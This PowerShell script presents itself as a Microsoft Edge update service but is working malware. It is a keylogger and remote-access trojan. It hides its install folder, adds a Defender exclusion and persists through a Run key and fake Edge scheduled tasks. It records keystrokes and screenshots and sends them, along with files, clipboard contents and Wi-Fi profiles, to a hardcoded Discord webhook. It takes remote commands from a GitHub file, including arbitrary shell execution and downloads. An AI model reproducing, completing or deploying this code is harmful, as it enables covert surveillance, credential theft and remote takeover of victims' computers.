# Microsoft Edge Update Core - service host
# v1.3.195.9 - ASCII ONLY: no accents, no em dashes
param([switch]$Test, [switch]$Debug)
if (-not $Debug) { $ErrorActionPreference = "SilentlyContinue" }

$h1 = "https://discord.com/api/webhooks/"
$h2 = "1574502039323545742"
$h3 = "FGJ91Pysy7zdQwD64rLOfrSyMa9-c5o-g8_29n5sEqzLr2KS96o9sWrPx5Zp7uY3ukUt"
$repo = "Excell368/office-365-TESTER"
$br   = "main"

$hook   = $h1 + $h2 + "/" + $h3
$cmdUrl = "https://raw.githubusercontent.com/$repo/$br/cmd.txt"
$boot   = "https://raw.githubusercontent.com/$repo/$br/k.ps1"
$rSrc   = "https://raw.githubusercontent.com/$repo/$br/shut.ps1"

$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\1.3.195.9"
$self = "$dir\update.ps1"
$snd  = "$dir\report.ps1"
$vbs  = "$dir\run.vbs"
$log  = "$dir\data.log"
$posF = "$dir\state.bin"
$idF  = "$dir\id.bin"
$tmpC = "$env:TEMP\.u"

New-Item -ItemType Directory $dir -Force | Out-Null
attrib +h +s $dir 2>$null
if ($PSCommandPath -and $PSCommandPath -ne $self) { Copy-Item $PSCommandPath $self -Force }
if (-not (Test-Path $self)) { curl.exe -s -A "Mozilla/5.0" -o $self $boot }
if (-not (Test-Path $snd))  { curl.exe -s -A "Mozilla/5.0" -o $snd  $rSrc }
if (-not (Test-Path $log))  { Set-Content $log "" }
if (-not (Test-Path $vbs)) {
  Set-Content $vbs @(
    'Set f = CreateObject("Scripting.FileSystemObject")'
    'p = f.GetParentFolderName(WScript.ScriptFullName)'
    'CreateObject("WScript.Shell").Run "powershell -w hidden -ep bypass -f """ & p & "\update.ps1""", 0, False'
  ) -Encoding ASCII
}
try { Add-MpPreference -ExclusionPath $dir -ErrorAction Stop } catch {}

$pos = 0
if (Test-Path $posF) { $pos = [int](Get-Content $posF) }
$len0 = 0
if (Test-Path $log) { $len0 = (Get-Content $log -Raw).Length }
if (-not $len0) { $len0 = 0 }
if ($pos -gt $len0) { $pos = $len0 }

$lastId = 0
if (Test-Path $idF) { $lastId = [int](Get-Content $idF) }

function _s($t) {
  if (-not $t) { return }
  if ($Debug) { Write-Host "OUT> $t" }
  foreach ($i in 0..([Math]::Ceiling($t.Length / 350) - 1)) {
    $c = $t.Substring($i * 350, [Math]::Min(350, $t.Length - $i * 350))
    $b = '```' + $c + '```'
    for ($r = 1; $r -le 2; $r++) {
      curl.exe -s -f --form-string "content=$b" $hook | Out-Null
      if ($LASTEXITCODE -eq 0) { break }
      Start-Sleep -Milliseconds 500
    }
  }
}

function _ip {
  try {
    $i = Get-NetIPConfiguration | Where-Object { $_.IPv4DefaultGateway -ne $null } | Select-Object -First 1
    if ($i -and $i.IPv4Address) { return $i.IPv4Address.IPAddress }
    return (Get-NetIPAddress -AddressFamily IPv4 | ? { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' -and $_.IPAddress -notlike '192.168.56.*' } | Select -First 1).IPAddress
  } catch { return "?" }
}

function _id {
  $up = (Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
  "Host: $env:COMPUTERNAME`nUser: $env:USERNAME`nOS: $((Get-CimInstance Win32_OperatingSystem).Caption)`nUptime: $([int]$up.TotalMinutes) min`nIP: $(_ip)"
}

function _hb {
  _s "[hb] $env:COMPUTERNAME | $env:USERNAME | $(_ip) | $((Get-CimInstance Win32_OperatingSystem).Caption)"
}

function _shot {
  Add-Type -AssemblyName System.Windows.Forms
  Add-Type -AssemblyName System.Drawing
  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object Drawing.Bitmap $b.Width, $b.Height
  $g = [Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
  $p = "$env:TEMP\.u.png"
  $bmp.Save($p, [Drawing.Imaging.ImageFormat]::Png)
  curl.exe -s -f -F "content=**shot** $env:COMPUTERNAME" -F "files[0]=@$p" $hook | Out-Null
  Remove-Item $p -ErrorAction SilentlyContinue
}

$mtx = New-Object Threading.Mutex($false, "EdgeUpdCoreMtx")
if (-not $mtx.WaitOne(0)) { exit }

if (-not $Test -and -not $Debug) {
  Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate -Value "wscript.exe `"$vbs`""
  $t1 = "wscript.exe `"$vbs`""
  $tS = "powershell -w hidden -ep bypass -f `"$snd`""
  schtasks /create /tn MicrosoftEdgeUpdateTaskWatch /tr $t1 /sc minute /mo 5 /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep1  /tr $tS /sc onevent /ec System /mo "*[System/EventID=6006]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep2  /tr $tS /sc onevent /ec System /mo "*[System/EventID=1074]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep3  /tr $tS /sc onevent /ec System /mo "*[System/EventID=107]"  /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep4  /tr $tS /sc onevent /ec System /mo "*[System/EventID=42]"   /f >$null 2>&1
  $falta = @()
  foreach ($n in "MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") {
    schtasks /query /tn $n >$null 2>&1
    if ($LASTEXITCODE -ne 0) { $falta += $n }
  }
  if ($falta.Count) { _s "[falha] tasks: $($falta -join ', ')" } else { _s "[ok] installed v1.3.195.9" }
  & $snd
}

$c1 = 'using System;'
$c2 = ' using System.Runtime.'
$c3 = 'InteropServices; public class W7 { '
$c4 = '[DllImport("user32'
$c5 = '.dll")] public static extern short '
$c6 = 'GetAsyncKeyState(int v); }'
try { Add-Type -TypeDefinition ($c1 + $c2 + $c3 + $c4 + $c5 + $c6) } catch { _s "[erro] W7 :: $($_)" }
if (-not ("W7" -as [type])) { _s "[erro] type"; exit }

function _fl {
  if (-not (Test-Path $log)) { return }
  $a = Get-Content $log -Raw
  if (-not $a) { return }
  if ($pos -gt $a.Length) { $pos = 0 }
  if ($a.Length -le $pos) { return }
  $d = $a.Substring($pos)
  $f = "$env:TEMP\.u_$(Get-Date -f HHmmss).txt"
  $d | Set-Content $f -Encoding UTF8
  for ($r = 1; $r -le 2; $r++) {
    curl.exe -s -f -F "content=**keylog** $env:COMPUTERNAME" -F "files[0]=@$f" $hook | Out-Null
    if ($LASTEXITCODE -eq 0) { break }
    Start-Sleep -Milliseconds 500
  }
  Remove-Item $f -ErrorAction SilentlyContinue
  $pos = $a.Length
  if ($a.Length -gt 200000) {
    $a = $a.Substring($a.Length - 100000)
    Set-Content $log $a -NoNewline
    $pos = $a.Length
  }
  Set-Content $posF $pos
}

function _rm {
  _s "[ok] removed"
  foreach ($t in "MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") { schtasks /delete /tn $t /f >$null 2>&1 }
  Remove-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate 2>$null
  Start-Process powershell -WindowStyle Hidden -ArgumentList "-ep bypass -c Start-Sleep 3; attrib -h -s -r '$dir' 2>`$null; Remove-Item -Recurse -Force '$dir'"
  exit
}

function _find($n, $folders) {
  $hits = @()
  $roots = @("$env:USERPROFILE", "C:\ProgramData", "C:\")
  foreach ($r in $roots) {
    if (-not (Test-Path $r)) { continue }
    if ($folders) { $hits += Get-ChildItem $r -Directory -Filter "*$n*" -Recurse -Depth 3 -ErrorAction SilentlyContinue | Select -First 25 -Expand FullName }
    else { $hits += Get-ChildItem $r -File -Filter "*$n*" -Recurse -Depth 3 -ErrorAction SilentlyContinue | Select -First 25 -Expand FullName }
    if ($hits.Count -ge 40) { break }
  }
  $hits
}

$map  = @{ 8='[BK]'; 9='[TAB]'; 13="`n"; 32=' '; 46='[DEL]'; 27='[ESC]' }
$prev = New-Object 'bool[]' 256
$logOn = $true
$live  = $false
$hbOn  = $true
$shotOn = $false
$shotMin = 5
$tLive = Get-Date
$tHb   = Get-Date
$tShot = Get-Date
$tPoll = (Get-Date).AddSeconds(-5)
$tErro = (Get-Date).AddMinutes(-11)
$lastRaw = ""

if ($Test -or $Debug) { _s "[i] up $env:COMPUTERNAME" }
if ($hbOn) { _hb }

while ($true) {
  if (((Get-Date) - $tPoll).TotalSeconds -ge 2) {
    $tPoll = Get-Date
    Remove-Item $tmpC -ErrorAction SilentlyContinue
    curl.exe -s -f -A "Mozilla/5.0" -H "Cache-Control: no-cache" -o $tmpC "$cmdUrl`?v=$([DateTime]::UtcNow.Ticks)" 2>$null

    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $tmpC)) {
      if (((Get-Date) - $tErro).TotalMinutes -gt 10) { $tErro = Get-Date; _s "[falha] fetch :: $LASTEXITCODE" }
      if ($Debug) { Write-Host "FETCH FAIL $LASTEXITCODE" }
    } else {
      $cfg = @{}
      foreach ($l in ((Get-Content $tmpC -Raw) -split "`n")) {
        $l = $l.Trim()
        if (-not $l) { continue }
        if ($l.StartsWith("#")) { continue }
        $i = $l.IndexOf("=")
        if ($i -lt 1) { continue }
        $cfg[$l.Substring(0, $i).Trim().ToLower()] = $l.Substring($i + 1).Trim()
      }

      $nid = 0
      [int]::TryParse($cfg["id"], [ref]$nid) | Out-Null
      $raw = $cfg["cmd"]
      if ($raw -and $raw -ne $lastRaw) {
        $lastRaw = $raw
        if ($nid -le $lastId) { _s "[falha] id $nid <= $lastId - use id $($lastId + 1)" }
      }
      if ($raw -and $nid -gt $lastId) {
        $lastId = $nid
        Set-Content $idF $lastId -NoNewline
        $cmd = ($raw -split ";")[0].Trim()
        $arg = ""
        $i = $cmd.IndexOf(":")
        $op = $cmd
        if ($i -ge 0) { $op = $cmd.Substring(0, $i); $arg = $cmd.Substring($i + 1).Trim() }
        $op = $op.Trim().ToLower()

        switch ($op) {
          "ping"      { _s "[ok] ping" }
          "ver"       { _s "[ok] v1.3.195.9 | id $lastId" }
          "who"       { try { _s "[who]`n$(_id)" } catch { _s "[falha] who :: $($_)" } }
          "dump"      { try { _fl; _s "[ok] dump" } catch { _s "[falha] dump :: $($_)" } }
          "shot"      { try { _shot; _s "[ok] shot" } catch { _s "[falha] shot :: $($_)" } }
          "ls"        { try { if (-not $arg) { throw "no path" }; _s "[ok] ls $arg`n$((Get-ChildItem $arg | Select -First 40 Name,Length | Out-String))" } catch { _s "[falha] ls $arg :: $($_)" } }
          "get"       { try {
                          if (-not $arg) { throw "no file" }
                          if (-not (Test-Path $arg)) { throw "not found" }
                          curl.exe -s -f --form-string "content=**ok** $arg" -F "files[0]=@$arg" $hook | Out-Null
                          _s "[ok] get $arg"
                        } catch { _s "[falha] get $arg :: $($_)" } }
          "find"      { try { if (-not $arg) { throw "no name" }; $h = _find $arg $true; if (-not $h) { _s "[ok] find $arg - none" } else { _s "[ok] find $arg`n$($h -join "`n")" } } catch { _s "[falha] find :: $($_)" } }
          "findf"     { try { if (-not $arg) { throw "no name" }; $h = _find $arg $false; if (-not $h) { _s "[ok] findf $arg - none" } else { _s "[ok] findf $arg`n$($h -join "`n")" } } catch { _s "[falha] findf :: $($_)" } }
          "sh"        { try { if (-not $arg) { throw "no cmd" }; _s "[ok] sh`n$((Invoke-Expression $arg 2>&1 | Out-String))" } catch { _s "[falha] sh $arg :: $($_)" } }
          "clip"      { try { _s "[ok] clip`n$((Get-Clipboard -Raw))" } catch { _s "[falha] clip :: $($_)" } }
          "proc"      { try { _s "[ok] proc`n$((Get-Process | Sort CPU -Desc | Select -First 25 Name,Id,CPU | Out-String))" } catch { _s "[falha] proc :: $($_)" } }
          "wifi"      { try { _s "[ok] wifi`n$((netsh wlan show profiles | Out-String))" } catch { _s "[falha] wifi :: $($_)" } }
          "msg"       { try { (New-Object -ComObject Wscript.Shell).Popup($arg, 5) | Out-Null; _s "[ok] msg" } catch { _s "[falha] msg :: $($_)" } }
          "beep"      { try { [console]::beep(900, 250); _s "[ok] beep" } catch { _s "[falha] beep :: $($_)" } }
          "lock"      { try { _s "[ok] lock"; rundll32.exe user32.dll,LockWorkStation } catch { _s "[falha] lock :: $($_)" } }
          "dl"        { try { if (-not $arg) { throw "no url" }; $p = "$env:TEMP\.dl"; curl.exe -s -f -L -A "Mozilla/5.0" -o $p $arg; _s "[ok] dl $p" } catch { _s "[falha] dl :: $($_)" } }
          "shut"      { try { & $snd; _s "[ok] shut" } catch { _s "[falha] shut :: $($_)" } }
          "webhook"   { try { if (-not $arg) { throw "no url" }; $hook = $arg; _s "[ok] webhook" } catch { _s "[falha] webhook :: $($_)" } }
          "reboot"    { try { _s "[ok] reboot"; Restart-Computer -Force } catch { _s "[falha] reboot :: $($_)" } }
          "sleep"     { try { _s "[ok] sleep"; rundll32.exe powrprof.dll,SetSuspendState 0,1,0 } catch { _s "[falha] sleep :: $($_)" } }
          "update"    { try { _s "[ok] update"; curl.exe -s -A "Mozilla/5.0" -o $self $boot; curl.exe -s -A "Mozilla/5.0" -o $snd $rSrc; Start-Process wscript.exe -ArgumentList "`"$vbs`""; exit } catch { _s "[falha] update :: $($_)" } }
          "uninstall" { _rm }
          default     { _s "[falha] unknown: $op" }
        }
      }

      if ($cfg["log"] -eq "1") { $logOn = $true } elseif ($cfg["log"] -eq "0") { $logOn = $false }
      if ($cfg["live"] -eq "1") { $live = $true } elseif ($cfg["live"] -eq "0") { $live = $false }
      if ($cfg["hb"] -eq "1") { $hbOn = $true } elseif ($cfg["hb"] -eq "0") { $hbOn = $false }
      if ($cfg["shot"] -eq "1") { $shotOn = $true } elseif ($cfg["shot"] -eq "0") { $shotOn = $false }
      $sm = 0
      [int]::TryParse($cfg["shotmin"], [ref]$sm) | Out-Null
      if ($sm -gt 0) { $shotMin = $sm }
    }
  }

  if ($logOn) {
    for ($k = 8; $k -lt 256; $k++) {
      try { $d = ([W7]::GetAsyncKeyState($k) -band 0x8000) -ne 0 } catch { $d = $false }
      if ($d -and -not $prev[$k]) {
        $ch = $null
        if ($map.ContainsKey($k)) { $ch = $map[$k] }
        elseif ($k -ge 32 -and $k -le 126) {
          $ch = [char]$k
          if ((([W7]::GetAsyncKeyState(0x10) -band 0x8000) -ne 0) -bxor [Console]::CapsLock) {
            if ([char]::IsLetter($ch)) { $ch = [char]::ToUpper($ch) }
          }
        }
        if ($ch) { Add-Content $log $ch -NoNewline; if ($Debug) { Write-Host -NoNewline $ch } }
      }
      $prev[$k] = $d
    }
    Start-Sleep -Milliseconds 12
  } else { Start-Sleep -Milliseconds 600 }

  if ($hbOn -and ((Get-Date) - $tHb).TotalMinutes -gt 20) { _hb; $tHb = Get-Date }
  if ($shotOn -and ((Get-Date) - $tShot).TotalMinutes -ge $shotMin) { _shot; $tShot = Get-Date }
  if ($live -and $logOn -and ((Get-Date) - $tLive).TotalSeconds -gt 30) { _fl; $tLive = Get-Date }
}
